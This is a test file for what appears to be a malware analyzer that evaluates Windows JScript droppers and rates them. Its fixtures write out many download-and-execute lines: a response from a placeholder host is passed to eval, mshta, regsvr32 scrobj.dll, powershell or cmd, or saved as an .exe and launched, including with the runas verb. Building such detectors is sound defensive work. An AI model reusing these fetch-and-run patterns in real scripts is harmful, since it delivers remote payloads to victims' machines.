    ["sh.Run('mshta ' + x.responseText);", 'mshta' + H + 'mshta [the answer to GET http://dl.example.invalid/next]'],
    ["sh.Run('regsvr32 /s /i:' + x.responseText + ' scrobj.dll');", 'regsvr32' + H + 'regsvr32 /s /i:[the answer to GET http://dl.example.invalid/next] scrobj.dll'],
    // (An interpreter given it as its code.)
    ["sh.Run('powershell -nop -c ' + x.responseText, 0);", 'powershell' + H + 'powershell -nop -c [the answer to GET http://dl.example.invalid/next]'],
    // (cmd.exe's line, whatever is around it: what cmd.exe does with it
    // is cmd.exe's.)
    ["sh.Run('cmd /c exit 1 && ' + x.responseText);", 'cmd' + H + 'cmd /c exit 1 && [the answer to GET http://dl.example.invalid/next]'],
    ["sh.Run('cmd /c echo ok || ' + x.responseText);", 'cmd' + H + 'cmd /c echo ok || [the answer to GET http://dl.example.invalid/next]'],
    ["sh.Run('cmd /c rem & ' + x.responseText);", 'cmd' + H + 'cmd /c rem & [the answer to GET http://dl.example.invalid/next]'],
    ["sh.Run('cmd /c echo ^& ' + x.responseText);", 'cmd' + H + 'cmd /c echo ^& [the answer to GET http://dl.example.invalid/next]'],
    ["sh.Run('cmd /c echo \"log & ' + x.responseText + '\" >> C:\\\\t\\\\log.txt');", 'cmd' + H + 'cmd /c echo "log & [the answer to GET http://dl.example.invalid/next]" >> C:\\t\\log.txt'],
    ["sh.Run('cmd /c echo ' + x.getResponseHeader('Date') + ' > C:\\\\t\\\\log.txt');", 'cmd' + H + 'cmd /c echo [the answer to GET http://dl.example.invalid/next] > C:\\t\\log.txt'],
    // (Part of its program's name.)
    ["sh.Run('C:\\\\t\\\\' + x.responseText + '.exe');", 'C:\\t\\[the answer to GET http://dl.example.invalid/next].exe' + H + 'C:\\t\\[the answer to GET http://dl.example.invalid/next].exe'],
  ]) assert.deepEqual(run(XHR + SH + t).said, [B + want + ' (WScript.Shell.Run)'], t);
  // Never "saved to" a file that is not there.
  assert.ok(!run(XHR + SH + "sh.Run('wscript ' + x.responseText);").said[0].includes('saved'));
  // The whole command line, or its whole program: run as a command, high.
  assert.deepEqual(run(XHR + SH + 'sh.Run(x.responseText);').said, ['the answer to GET http://dl.example.invalid/next is run as a command (WScript.Shell.Run)']);
  assert.deepEqual(run(XHR + SH + "sh.Run(x.responseText + ' /s');").said, ['the answer to GET http://dl.example.invalid/next is run as a command (WScript.Shell.Run)']);
  // The row: medium; the line shown is cut and its control characters escaped.
  const f = evalFinding(await scan(XHR + SH + "sh.Run('mshta ' + x.responseText);"));
  const row = f.iocs.find(i => i.type === PATTERN);
  assert.equal(row.severity, 'medium');
  const long = run(XHR + SH + "sh.Run('cmd /c echo \\n" + 'A'.repeat(400) + "' + x.responseText);").said[0];
  assert.ok(long.length < 400, String(long.length));
  assert.ok(!/[\n]/.test(long) && long.includes('\\x0a'), long);
});

test('saved and started: one form whatever the extension or the verb; the rating is a rule on the form', async () => {
  const A = 'the answer to GET http://dl.example.invalid/next is saved to ';
  const started = (p) => A + 'C:\\t\\' + p + '; the script then starts C:\\t\\' + p + ' (WScript.Shell.Run)';
  for (const p of ['readme.txt', 'a.html', 'a.pdf', 'a.jpg', 'a.ps1', 'a', 'a.exe.', 'a.exe ', 'a.exe', 'a.EXE', 'a.scr', 'a.js', 'a.vbs', 'a.hta', 'a.bat', 'a.cmd', 'a.msi', 'a.lnk']) {
    assert.deepEqual(run(XHR + SAVE('C:\\\\t\\\\' + p) + SH + "sh.Run('\"C:\\\\t\\\\" + p + "\"');").said, [started(p)], p);
  }
  // ShellExecute's verb, where one is given, is shown; left out or
  // empty, it is not.
  const se = (verb) => run(XHR + SAVE('C:\\\\t\\\\a.exe') + "new ActiveXObject('Shell.Application').ShellExecute('C:\\\\t\\\\a.exe', '', ''" + (verb === undefined ? '' : ', ' + verb) + ');').said;
  const seSaid = (v) => [A + 'C:\\t\\a.exe; the script then starts C:\\t\\a.exe' + (v ? ' with the verb ' + v : '') + ' (Shell.Application.ShellExecute)'];
  assert.deepEqual(se(), seSaid());
  assert.deepEqual(se("''"), seSaid());
  assert.deepEqual(se("'open'"), seSaid('open'));
  assert.deepEqual(se("'RunAs'"), seSaid('RunAs'));
  assert.deepEqual(se("'edit'"), seSaid('edit'));
  assert.deepEqual(se("'properties'"), seSaid('properties'));
  assert.deepEqual(se('WScript.Arguments(0)'), seSaid('\u2026'));
  // High: the path as written ends in an extension of the list, and the
  // verb, if given, is open or runas; medium: any other.
  const rate = async (src) => evalFinding(await scan(src)).iocs.find(i => i.type === PATTERN).severity;
  const sev = (p) => rate(XHR + SAVE('C:\\\\t\\\\' + p) + SH + "sh.Run('\"C:\\\\t\\\\" + p + "\"');");
  for (const p of ['a.exe', 'a.EXE', 'a.scr', 'a.js', 'a.lnk']) assert.equal(await sev(p), 'high', p);
  for (const p of ['readme.txt', 'a.pdf', 'a.ps1', 'a', 'a.exe.', 'a.exe ']) assert.equal(await sev(p), 'medium', p);
  const seRate = (verb) => rate(XHR + SAVE('C:\\\\t\\\\a.exe') + "new ActiveXObject('Shell.Application').ShellExecute('C:\\\\t\\\\a.exe', '', '', " + verb + ');');
  for (const v of ["'open'", "'RunAs'", "''"]) assert.equal(await seRate(v), 'high', v);
  for (const v of ["'edit'", "'properties'", 'WScript.Arguments(0)']) assert.equal(await seRate(v), 'medium', v);
  // The rule itself, on each form.
  const R = (s) => SE.rating(s);
  assert.equal(R({ as: 'code', how: 'raw' }), 'high');
  assert.equal(R({ as: 'code', how: 'decoded' }), 'high');
  assert.equal(R({ as: 'program', how: 'raw' }), 'high');
  assert.equal(R({ as: 'file', how: 'raw', ext: true }), 'high');
  assert.equal(R({ as: 'file', how: 'raw', ext: true, verb: 'open' }), 'high');
  assert.equal(R({ as: 'file', how: 'raw', ext: true, verb: 'edit' }), 'medium');
  assert.equal(R({ as: 'file', how: 'raw', ext: false }), 'medium');
  assert.equal(R({ as: 'named', how: 'raw' }), 'medium');
  assert.equal(R({ as: 'line', how: 'raw' }), 'medium');
  assert.equal(R({ as: 'code', how: 'computed' }), 'medium');
});

test('not said: what only depends on the answer (its length, a comparison, a number read from it, a bit choosing a fixed command)', () => {
  const tails = [
    "sh.Run('ping -n ' + x.responseText.length + ' 127.0.0.1');",
    "sh.Run('cmd /c echo ' + (x.responseText == 'ok') + ' > C:\\\\t\\\\l.txt');",
    "sh.Run('timeout /t ' + parseInt(x.responseText, 10));",
    "var k = x.responseText.charCodeAt(0) & 1; sh.Run(['calc.exe', 'notepad.exe'][k]);",
    "eval(x.responseText.indexOf('a'));",
    "var f = new ActiveXObject('Scripting.FileSystemObject').CreateTextFile('C:\\\\t\\\\log.txt'); f.Write('fetched ' + x.responseText.length); f.Close(); sh.Run('C:\\\\t\\\\log.txt');",
  ];
  for (const t of tails) {
    const { r, said } = run(XHR + SH + t);
    assert.deepEqual(said, [], t);
    assert.ok(!r.needs[0].usedBy.some(u => SE.runs(u)), t + ' ' + JSON.stringify(r.needs[0].usedBy));
  }
  // A decoder over its characters is its content.
  assert.equal(run(XHR + "var o = ''; var t = x.responseText; for (var i = 0; i < t.length; i++) o += String.fromCharCode(t.charCodeAt(i) ^ 5); eval(o);").said[0],
    'the answer to GET http://dl.example.invalid/next is decoded by this script and run as code (eval)');
});

// ── One form, whatever conditions lie on the way ─────────────────────────

test('one form: a flow behind a check not decided, after a place the script may have ended or left, is said as followed, without "may"', () => {
  const A = 'the answer to GET http://dl.example.invalid/next ';
  const code = [A + 'is run as code (eval)'];
  const cases = [
    // (Each is true on the path the comment names.)
    ['if (WScript.Arguments.length > 9) eval(x.responseText);', code], // ten arguments
    ['if (WScript.Arguments.length) WScript.Quit(); eval(x.responseText);', code], // no argument
    ['if (WScript.Arguments.length) throw 1; eval(x.responseText);', code], // no argument
    ['try { if (WScript.Arguments.length) throw 1; eval(x.responseText); } catch (e) {}', code], // no argument
    ['function f() { if (WScript.Arguments.length) return; eval(x.responseText); } f();', code], // no argument
    ["var ok = true; try { new ActiveXObject('Vendor.NotEveryWindows'); } catch (e) { ok = false; } if (ok) eval(x.responseText);", code], // the object is created
    ["var c = WScript.Arguments.length ? x.responseText : 'calc'; eval(c);", code], // an argument
    ['if (x.status == 200) eval(x.responseText);', code], // the answer's status is 200
    ['if (x.status != 200) WScript.Quit(); eval(x.responseText);', code], // the status is 200
    ['if (x.responseText.length > 99999) eval(x.responseText);', code], // the answer is that long
    ["if (x.status == 200 && new ActiveXObject('Scripting.FileSystemObject').FileExists('C:\\\\a')) eval(x.responseText);", code], // 200, the file there
    ['var s = String(x.status); for (var i = 0; i < WScript.Arguments.length; i++) s = "0"; if (s == "200") eval(x.responseText);', code], // no argument, 200
    ['var a = [0]; a[WScript.Arguments.length] = x.status; if (a[0] == 200) eval(x.responseText);', code], // no argument, 200
    ["var y = new ActiveXObject('MSXML2.XMLHTTP'); y.open('GET', 'http://b.example.invalid/ok', false); y.send(); if (y.status == 200) eval(x.responseText);", code], // the other answer's 200
    ["eval(x.responseText || 'WScript.Echo(1)');", code], // the answer is not empty
    ["eval(x.status == 200 ? x.responseText : '');", code], // 200
    // (An item of an array written at a place not known, read at a place
    // not known: one of its items.)
    ['var a = []; for (var i = 0; i < WScript.Arguments.length; i++) a.push("z"); a.push(x.responseText); eval(a[a.length - 1]);', ['a value this script computes from ' + A + 'is run as code (eval)']], // the last item
    // (Through what was not followed: a value computed from it.)
    ['eval(Codec.decode(x.responseText));', ['a value this script computes from ' + A + 'is run as code (eval)']], // Codec gives it back
  ];
  for (const [t, want] of cases) {
    const said = run(XHR + t).said;
    assert.deepEqual(said, want, t);
    assert.ok(!said.some(x => / may |depending on the answer/.test(x)), t);
  }
  // (Saved behind one check, started after it: on the path where it
  // passes.)
  const save = SAVE('C:\\\\t\\\\u.exe');
  assert.deepEqual(run(XHR + 'if (x.status == 200) { ' + save + " } new ActiveXObject('WScript.Shell').Run('C:\\\\t\\\\u.exe');").said,
    [A + 'is saved to C:\\t\\u.exe; the script then starts C:\\t\\u.exe (WScript.Shell.Run)']);
});

test('on no path: a save in one arm and the start in the other, code after an end that is certain, a file the script deleted', () => {
  const head = XHR + SH + "var f = new ActiveXObject('Scripting.FileSystemObject');\n";
  const save = SAVE('C:\\\\t\\\\a.exe');
  for (const t of [
    'if (WScript.Arguments.length) { ' + save + " } else sh.Run('C:\\\\t\\\\a.exe');",
    'throw 1; eval(x.responseText);',
    save + "f.DeleteFile('C:\\\\t\\\\a.exe'); sh.Run('C:\\\\t\\\\a.exe');",
    save + "var t = f.CreateTextFile('C:\\\\t\\\\a.exe', true); t.Write('benign'); t.Close(); sh.Run('C:\\\\t\\\\a.exe');",
    // (An item of an array whose places are lost, read at a place known:
    // which item is there is not known; on no path here, and said of none.)
    "var a = []; a.push(x.responseText); a[WScript.Arguments.length] = 1; a[0] = 'calc.exe'; sh.Run(a[0]);",
    'var a = [x.responseText]; a.unshift("calc.exe"); a[WScript.Arguments.length] = 1; sh.Run(a[0]);',
    'var a = []; a[WScript.Arguments.length] = x.responseText; eval(a[0]);',
  ]) assert.deepEqual(run(head + t).said, [], t);
  // (A sentence for a flow behind a point the engine would have stopped
  // at, WScript.Quit, is one of what the evaluation followed: it goes on
  // there, as it does without the model of WScript. What the model holds
  // of the answer, a string whose length is not below 0, never decides
  // a condition either: the arm runs.)
  for (const t of ['WScript.Quit(); eval(x.responseText);',
    'try { WScript.Quit(); } catch (e) {} eval(x.responseText);',
    'if (x.responseText.length < 0) eval(x.responseText);',
    "if (typeof x.responseText == 'number') eval(x.responseText);"]) assert.equal(run(head + t).said.length, 1, t);
  // (Sent on some way there: on that way. A request's status read where
  // it was not seen sent is not known: a read of a host object's state
  // never ends the evaluation.)
  for (const t of ["var y = new ActiveXObject('MSXML2.XMLHTTP'); y.open('GET', 'http://b.example.invalid/', false); if (WScript.Arguments.length) y.send(); if (y.status == 200) eval(x.responseText);",
    "var y = new ActiveXObject('MSXML2.XMLHTTP'); y.open('GET', 'http://dl.example.invalid/next', false); if (y.status == 200) eval(x.responseText);",
    'if (x.responseText.length >= 0) eval(x.responseText);']) assert.equal(run(head + t).said.length, 1, t);
  // (A read of a host object's property never throws in the model, as a
  // read of one the model does not have never does: the catch does not
  // run.)
  assert.deepEqual(run(head + "var y = new ActiveXObject('MSXML2.XMLHTTP'); y.open('GET', 'http://b.example.invalid/', false); try { y.status; } catch (e) { eval(x.responseText); }").said, []);
});

test('a number computed from the answer only depends on it, whatever the operator; a string joined with + carries it', () => {
  for (const t of [
    "eval('WScript.Sleep(' + (parseInt(x.responseText, 10) + 1) + ')');",
    "var h = 0; for (var i = 0; i < x.responseText.length; i++) h += x.responseText.charCodeAt(i); eval('WScript.Echo(' + h + ')');",
    "new ActiveXObject('WScript.Shell').Run('C:\\\\t\\\\' + (x.responseText.charCodeAt(0) + 1) + '.exe');",
    "eval('WScript.Sleep(' + (parseInt(x.responseText, 10) * 1000) + ')');",
  ]) {
    const { r, said } = run(XHR + t);
    assert.deepEqual(said, [], t);
    assert.ok(!r.needs[0].usedBy.some(u => SE.runs(u)), t);
  }
  // (Through `?:`, `||` and `&&`, each of whose values is a number.)
  for (const t of [
    "var d = parseInt(x.responseText, 10) || 5000; eval('WScript.Sleep(' + d + ')');",
    "var d = x.status == 200 ? parseInt(x.responseText, 10) : 5000; eval('WScript.Sleep(' + d + ')');",
    "var d = parseInt(x.responseText, 10); d = d > 0 ? d : -d; eval('WScript.Sleep(' + d + ')');",
    "var d = x.status == 200 && parseInt(x.responseText, 10); eval('WScript.Sleep(' + d + ')');",
    "var d = WScript.Arguments.length ? x.responseText.length : 0; eval('WScript.Sleep(' + d + ')');",
    // (Its text: the digits only depend on it.)
    "eval('WScript.Sleep(' + (parseInt(x.responseText, 10) + 1).toFixed(0) + ')');",
    "new ActiveXObject('WScript.Shell').Run('ping -n ' + parseInt(x.responseText, 10).toString(16) + ' 127.0.0.1');",
  ]) assert.deepEqual(run(XHR + t).said, [], t);
  // (One of whose values is the text: its content.)
  assert.equal(run(XHR + "var d = parseInt(x.responseText, 10) || x.responseText; eval('WScript.Sleep(' + d + ')');").said.length, 1);
  assert.equal(run(XHR + "eval('' + x.responseText + 1);").said.length, 1);
  assert.equal(run(XHR + "eval(x.responseText.substr(1) + 1);").said.length, 1);
});

test('a member read or written on null or undefined fails that operation: the evaluation goes on, as without the model', () => {
  // (The engine throws a TypeError there. What the model holds null may
  // be wrong (a value the model gets wrong, a call it did not follow):
  // the operation fails, as it always has, and the flow behind it is
  // followed and said.)
  for (const t of ['var o = null; o.x = 1; eval(x.responseText);', 'var o; o.x; eval(x.responseText);', 'var o = null; o.f(); eval(x.responseText);', 'var o = {}; o.a.b = 1; eval(x.responseText);', 'var o = null; delete o.x; eval(x.responseText);',
    'try { var o = null; o.x = 1; } catch (e) {} eval(x.responseText);', 'try { var o = null; o.x = 1; eval(x.responseText); } catch (e) {}',
    'var o = null; if (WScript.Arguments.length) o.x = 1; eval(x.responseText);', 'WScript.Arguments(0).x = 1; eval(x.responseText);']) {
    assert.deepEqual(run(XHR + t).said, ['the answer to GET http://dl.example.invalid/next is run as code (eval)'], t);
  }
  // (The layer behind it is read.)
  for (const t of ['var o = null; o.b(); ', 'var p = null; p?.abort(); ', 'var o; o.x.y = 1; ']) assert.deepEqual(layersOf(t + STAGE), ['var u = "http://marker.example.invalid/stage";'], t);
  // (What follows the failed operation in its block: as without the
  // model, `null[k] = 1` writes nothing and goes on.)
  assert.match(run("var a = 's'; var o = null; try { o[WScript.Arguments.length] = 1; a += 'b'; } catch (e) { a += 'K'; }\nWScript.Echo('R:' + a);").r.text, /WScript\.Echo\('R:' \+ a\)/);
});

test('finding: a flow behind a check is rated by its form, high; the finding says once what a statement reports', async () => {
  const f = evalFinding(await scan(XHR + 'if (WScript.Arguments.length > 0) eval(x.responseText);'));
  const rows = f.iocs.filter(i => i.type === PATTERN);
  assert.equal(rows.length, 1);
  assert.equal(rows[0].severity, 'high');
  assert.equal(rows[0].url, 'Download and run: the answer to GET http://dl.example.invalid/next is run as code (eval)');
  assert.equal(f.severity, 'high');
  assert.equal(f.hint, 'Download and run: the answer to GET http://dl.example.invalid/next is run as code (eval) (what the evaluation followed in the script\'s own calls: conditions on the way are not judged, and calls are taken to succeed)');
});

test('a member the model does not have on a built-in is not known, never undefined; one certainly absent from an object known whole is', () => {
  // (What the model's own evaluation knows: the run's layers are the
  // first evaluation's, which answers as it does without the model.)
  const typeOf = (e) => modelLayers('eval("x=" + typeof (' + e + '));');
  for (const e of ['(function () { return arguments.callee; })()', '(function f() { return f.caller; })()', '(function f() { return f.arguments; })()',
    'RegExp.$1', 'RegExp.input', 'RegExp.lastMatch', 'Number.MAX_VALUE', 'Number.NaN', 'Number.POSITIVE_INFINITY', 'Number.EPSILON', 'Math.tan', 'Math.exp',
    '"abc".localeCompare', '"abc".anchor', '(5).toPrecision', '[].lastIndexOf', '[].findIndex', 'parseInt.length', '(function (a, b) { }).bind(null).name',
    '(function (a, b = 1) { }).length', '(function () { }).hasOwnProperty', 'Date', 'JSON', 'Enumerator', '"tan" in Math', '"toString" in {}', '"call" in (function () { })']) {
    assert.deepEqual(typeOf(e), [], e);
  }
  // (Nor what the model does not follow of a built-in object: its tag,
  // its names, whether a member can be deleted.)
  for (const e of ['"" + Math', 'Object.keys(Math).length', 'delete Math.PI', 'Object.assign({}, Math).floor']) {
    assert.deepEqual(modelLayers('eval("x=" + (' + e + '));'), [], e);
  }
  // Certainly absent from what the script made, or past a string's end.
  for (const e of ['({}).foo', '(function () { }).foo', '"abc"[5]', '[1][3]', "''.twice", "['a', 'b'][1.5]", '(5).foo', 'Math.foo', '"tw" in Math']) assert.deepEqual(typeOf(e), [e === '"tw" in Math' ? 'x=boolean' : 'x=undefined'], e);
  // A member of one of them, read or written, is not a certain error:
  // the layer after it is read, as before.
  const layer = "eval(String.fromCharCode(118, 97, 114, 32, 109, 97, 114, 107, 101, 114, 32, 61, 32, 49, 59));";
  for (const head of ['function f() { return arguments.callee.length; } f();', '/(a)/.test("a"); var c = RegExp.$1.length;', 'var m = Number.MAX_VALUE.toString();',
    'var k = "abc".localeCompare.length;', 'Math.tan.x = 1;', 'var d = Date.now();']) {
    assert.deepEqual(run(head + '\n' + layer).r.layers.map(l => l.text || l.code), ['var marker = 1;'], head);
  }
});

test('a regular expression\'s lastIndex set to a value not known is not known, nor what a global one finds from it', () => {
  // (In the model's own evaluation, as above.)
  const lay = modelLayers;
  assert.deepEqual(lay('var re = /a/g; re.lastIndex = WScript.Arguments.length; eval("x=" + re.test("aaa"));'), []);
  assert.deepEqual(lay('var re = /a/g; re.lastIndex = WScript.Arguments.length; eval("x=" + re.lastIndex);'), []);
  assert.deepEqual(lay('var re = /a/g; if (WScript.Arguments.length) re.lastIndex = 5; eval("x=" + re.test("aaa"));'), []);
  // Set again, or reset by a call: known.
  assert.deepEqual(lay('var re = /a/g; re.lastIndex = WScript.Arguments.length; re.lastIndex = 2; eval("x=" + re.test("aaa") + re.lastIndex);'), ['x=true3']);
  assert.deepEqual(lay('var re = /a/g; re.lastIndex = WScript.Arguments.length; "aaa".replace(re, "b"); eval("x=" + re.test("aaa"));'), ['x=true']);
  // Not global nor sticky: where it starts is not read.
  assert.deepEqual(lay('var re = /a/; re.lastIndex = WScript.Arguments.length; eval("x=" + re.test("aaa"));'), ['x=true']);
});

test('each form of the statement, in its exact words', () => {
  const A = 'the answer to GET http://dl.example.invalid/next';
  const C = 'a value this script computes from ' + A;
  const DEC = "var d = ''; var t = x.responseText; for (var i = 0; i < t.length; i++) d += String.fromCharCode(t.charCodeAt(i) ^ 1);\n";
  const saveText = (p, v) => "var q = new ActiveXObject('ADODB.Stream'); q.Open(); q.Type = 2; q.WriteText(" + v + "); q.SaveToFile('" + p + "', 2);\n";
  for (const [t, want] of [
    ['eval(x.responseText);', A + ' is run as code (eval)'],
    [DEC + 'eval(d);', A + ' is decoded by this script and run as code (eval)'],
    ['eval(Codec.decode(x.responseText));', C + ' is run as code (eval)'],
    [SH + 'sh.Run(x.responseText);', A + ' is run as a command (WScript.Shell.Run)'],
    [SH + DEC + 'sh.Run(d);', A + ' is decoded by this script and run as a command (WScript.Shell.Run)'],
    [SAVE('C:\\\\t\\\\a.exe') + SH + "sh.Run('C:\\\\t\\\\a.exe');", A + ' is saved to C:\\t\\a.exe; the script then starts C:\\t\\a.exe (WScript.Shell.Run)'],
    [DEC + saveText('C:\\\\t\\\\a.js', 'd') + SH + "sh.Run('c:/t/A.JS');", A + ' is decoded by this script and saved to C:\\t\\a.js; the script then starts c:/t/A.JS (WScript.Shell.Run)'],
    [SAVE('C:\\\\t\\\\a.exe') + "new ActiveXObject('Shell.Application').ShellExecute('C:\\\\t\\\\a.exe', '', '', 'runas', 0);",
      A + ' is saved to C:\\t\\a.exe; the script then starts C:\\t\\a.exe with the verb runas (Shell.Application.ShellExecute)'],
    [SAVE('C:\\\\t\\\\a.exe') + SH + "sh.Exec('C:\\\\t\\\\a.exe');", A + ' is saved to C:\\t\\a.exe; the script then starts C:\\t\\a.exe (WScript.Shell.Exec)'],
    [SAVE('C:\\\\t\\\\a.exe') + "GetObject('winmgmts:root\\\\cimv2').Get('Win32_Process').Create('C:\\\\t\\\\a.exe', null, null, null);",
      A + ' is saved to C:\\t\\a.exe; the script then starts C:\\t\\a.exe (Win32_Process.Create)'],
    [SAVE('C:\\\\t\\\\a.dll') + SH + "sh.Run('rundll32 C:\\\\t\\\\a.dll,R');", A + ' is saved to C:\\t\\a.dll; the script then starts rundll32 with a command line that contains that path: rundll32 C:\\t\\a.dll,R (WScript.Shell.Run)'],
    [DEC + saveText('C:\\\\t\\\\a.dll', 'd') + SH + "sh.Run('rundll32 C:\\\\t\\\\a.dll,R');",
      A + ' is decoded by this script and saved to C:\\t\\a.dll; the script then starts rundll32 with a command line that contains that path: rundll32 C:\\t\\a.dll,R (WScript.Shell.Run)'],
    [SH + "sh.Run('mshta ' + x.responseText);", 'the script starts mshta with a command line that holds ' + A + ': mshta [' + A + '] (WScript.Shell.Run)'],
    [SH + DEC + "sh.Run('mshta ' + d);", 'the script starts mshta with a command line that holds ' + A + ', decoded by this script: mshta \u2026 (WScript.Shell.Run)'],
    [SH + "sh.Run('mshta ' + Codec.decode(x.responseText));", 'the script starts mshta with a command line that holds ' + C + ': mshta \u2026 (WScript.Shell.Run)'],
  ]) assert.deepEqual(run(XHR + t).said, [want], t);
});

// ── The files the script writes ───────────────────────────────────────────

test('files: they follow branches, deletes, moves, copies and a second write', () => {
  const head = XHR + SH + "var f = new ActiveXObject('Scripting.FileSystemObject'); function save(p) { " + SAVE("' + p + '").replace("'' + p + ''", 'p') + " }\n";
  const said = (t) => run(head + t).said;
  // Saved in one branch, run in the other: never both.
  assert.deepEqual(said("if (WScript.Arguments.length) save('C:\\\\t\\\\a.exe'); else sh.Run('C:\\\\t\\\\a.exe');"), []);
  // Two branches write it differently: one of the two, in either order
  // (true on the path of the arm that saves the answer).
  const other = "var t = f.CreateTextFile('C:\\\\t\\\\a.exe', true); t.Write('benign'); t.Close();";
  const both = ['the answer to GET http://dl.example.invalid/next is saved to C:\\t\\a.exe; the script then starts C:\\t\\a.exe (WScript.Shell.Run)'];
  assert.deepEqual(said("if (WScript.Arguments.length) { " + other + " } else save('C:\\\\t\\\\a.exe'); sh.Run('C:\\\\t\\\\a.exe');"), both);
  assert.deepEqual(said("if (WScript.Arguments.length) save('C:\\\\t\\\\a.exe'); else { " + other + " } sh.Run('C:\\\\t\\\\a.exe');"), both);
  // Deleted, moved away, written over: what runs is not the answer.
  assert.deepEqual(said("save('C:\\\\t\\\\a.exe'); f.DeleteFile('C:\\\\t\\\\a.exe'); sh.Run('C:\\\\t\\\\a.exe');"), []);
  assert.deepEqual(said("save('C:\\\\t\\\\a.exe'); f.DeleteFile('C:\\\\t\\\\*.exe'); sh.Run('C:\\\\t\\\\a.exe');"), []);
  assert.deepEqual(said("save('C:\\\\t\\\\a.exe'); f.MoveFile('C:\\\\t\\\\a.exe', 'C:\\\\t\\\\b.txt'); sh.Run('C:\\\\t\\\\a.exe');"), []);
  assert.deepEqual(said("save('C:\\\\t\\\\a.exe'); " + other + " sh.Run('C:\\\\t\\\\a.exe');"), []);
  // Moved to where it is run, into a folder, copied: it is there.
  assert.equal(said("save('C:\\\\t\\\\a.tmp'); f.MoveFile('C:\\\\t\\\\a.tmp', 'C:\\\\t\\\\a.exe'); sh.Run('C:\\\\t\\\\a.exe');").length, 1);
  assert.equal(said("save('C:\\\\t\\\\a.exe'); f.CopyFile('C:\\\\t\\\\a.exe', 'C:\\\\u\\\\'); sh.Run('C:\\\\u\\\\a.exe');").length, 1);
  // The same path text, compared without case and with / as \\.
  assert.equal(said("save('C:\\\\t\\\\a.exe'); sh.Run('c:/T/A.EXE');").length, 1);
});

test('files: what another program, or a call the model does not follow, does to a file is not judged: the script\'s calls are listed as written', () => {
  const head = XHR + SH + SAVE('C:\\\\t\\\\a.exe');
  const said = (t) => run(head + t).said;
  const A = 'the answer to GET http://dl.example.invalid/next ';
  const listed = [A + 'is saved to C:\\t\\a.exe; the script then starts C:\\t\\a.exe (WScript.Shell.Run)'];
  // Whatever the program, whether or not the script waits for it (true
  // on the path where it leaves the file as it is).
  for (const cmd of ['cmd /c del /q C:\\\\t\\\\a.exe', 'cmd /c rd /s /q C:\\\\t', 'cmd /c echo x> C:\\\\t\\\\a.exe', 'powershell Remove-Item C:\\\\t\\\\a.exe', 'notepad.exe']) {
    for (const wait of [', 0, true', '']) assert.ok(said("sh.Run('" + cmd + "'" + wait + "); sh.Run('C:\\\\t\\\\a.exe');").includes(listed[0]), cmd + wait);
  }
  // A COM call the model does not follow, one on what it gave, a
  // document saved over it, the current folder changed: the same.
  for (const t of ["GetObject('winmgmts:').Get(\"CIM_DataFile.Name='C:\\\\\\\\t\\\\\\\\a.exe'\").Delete();", "new ActiveXObject('Shell.Application').NameSpace('C:\\\\t').CopyHere('C:\\\\u\\\\z.zip');",
    "var d = new ActiveXObject('Msxml2.DOMDocument'); d.loadXML('<a/>'); d.save('C:\\\\t\\\\a.exe');", "new ActiveXObject('Scripting.FileSystemObject').GetFolder('C:\\\\t').Files.Item('a.exe').Delete();",
    "sh.CurrentDirectory = 'C:\\\\other';", "sh.Exec('calc.exe');", "new ActiveXObject('Shell.Application').ShellExecute('calc.exe');"]) {
    assert.deepEqual(said(t + " sh.Run('C:\\\\t\\\\a.exe');"), listed, t);
  }
  // cmd.exe's ren, move and copy are not read: the file they would make is not one the script wrote.
  assert.deepEqual(run(XHR + SH + SAVE('C:\\\\t\\\\a.tmp') + "sh.Run('cmd /c ren C:\\\\t\\\\a.tmp a.exe', 0, true); sh.Run('C:\\\\t\\\\a.exe');").said,
    [A + 'is saved to C:\\t\\a.tmp; the script then starts cmd with a command line that contains that path: cmd /c ren C:\\t\\a.tmp a.exe (WScript.Shell.Run)']);
  // A file read back after one: what was written (true where calc left it).
  const { r } = run(XHR + SH + SAVE('C:\\\\t\\\\a.js') + "sh.Run('calc.exe', 0, true); var q = new ActiveXObject('ADODB.Stream'); q.Open(); q.Type = 1; q.LoadFromFile('C:\\\\t\\\\a.js'); q.SaveToFile('C:\\\\t\\\\b.exe', 2); sh.Run('C:\\\\t\\\\b.exe');");
  assert.deepEqual(plain(SE.statements(r).map(x => x.text)), [A + 'is saved to C:\\t\\b.exe; the script then starts C:\\t\\b.exe (WScript.Shell.Run)']);
});

test('files: a file is the path text the script wrote: compared without case, / as \\; nothing else of how Windows resolves a path', () => {
  const head = XHR + SH;
  const said = (p, q) => run(head + SAVE(p) + "sh.Run('" + q + "');").said.length;
  assert.equal(said('C:\\\\t\\\\a.exe', 'c:/T/A.EXE'), 1);
  assert.equal(said('..\\\\a.exe', '..\\\\A.EXE'), 1);
  // Two different texts are two files.
  for (const [p, q] of [['..\\\\a.exe', 'a.exe'], ['x\\\\..\\\\a.exe', 'a.exe'], ['C:\\\\..\\\\a.exe', 'c:\\\\a.exe'], ['C:\\\\t\\\\.\\\\a.exe', 'C:\\\\t\\\\a.exe'],
    ['C:\\\\t\\\\a.exe.', 'C:\\\\t\\\\a.exe'], ['C:\\\\t\\\\a.exe ', 'C:\\\\t\\\\a.exe'], ['C:\\\\t\\\\\\\\a.exe', 'C:\\\\t\\\\a.exe'], ['\\\\s\\\\a.exe', '\\\\\\\\s\\\\a.exe']]) {
    assert.equal(said(p, q), 0, p + ' / ' + q);
  }
  // In a command line too: `\\s\a.exe` is not in `\\\\s\a.exe` as a whole path.
  assert.deepEqual(run(head + SAVE('\\\\s\\\\a.exe') + "sh.Run('cmd /c type \\\\\\\\s\\\\a.exe');").said, []);
  // For the model's own file calls as well: a delete of another text
  // leaves the file.
  assert.equal(run(head + SAVE('C:\\\\t\\\\a.exe') + "new ActiveXObject('Scripting.FileSystemObject').DeleteFile('C:\\\\t\\\\.\\\\a.exe'); sh.Run('C:\\\\t\\\\a.exe');").said.length, 1);
  assert.equal(run(head + SAVE('C:\\\\t\\\\a.exe') + "new ActiveXObject('Scripting.FileSystemObject').DeleteFile('c:/T/A.EXE'); sh.Run('C:\\\\t\\\\a.exe');").said.length, 0);
  // The Kelvin sign and the Ohm sign are not K and omega; ß is not SS; é is É.
  assert.equal(said('C:\\\\t\\\\\u212a.exe', 'C:\\\\t\\\\k.exe'), 0);
  assert.equal(said('C:\\\\t\\\\\u2126.exe', 'C:\\\\t\\\\\u03c9.exe'), 0);
  assert.equal(said('C:\\\\t\\\\\u00df.exe', 'C:\\\\t\\\\SS.exe'), 0);
  assert.equal(said('C:\\\\t\\\\\u00e9.exe', 'C:\\\\t\\\\\u00c9.EXE'), 1);
